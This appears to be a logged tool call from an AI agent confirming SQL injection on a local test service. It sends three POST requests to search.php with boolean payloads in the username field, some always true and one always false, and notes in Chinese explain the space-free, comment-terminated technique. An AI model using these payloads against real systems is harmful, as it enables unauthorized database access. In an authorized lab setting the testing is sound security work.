# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_sqli_true","params":{"form":{"username":"admin'||1#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"无空格恒真 payload，注释闭合尾部单引号","tool_name":"do_http_request"},{"identifier":"search_sqli_false","params":{"form":{"username":"admin'||0#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"无空格恒假 payload，作为差分对照","tool_name":"do_http_request"},{"identifier":"search_sqli_true_nonexist","params":{"form":{"username":"zzz'||1#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"不存在的用户名 + 恒真，验证逻辑被注入控制","tool_name":"do_http_request"}],"identifier":"confirm_sqli_differential"}
```

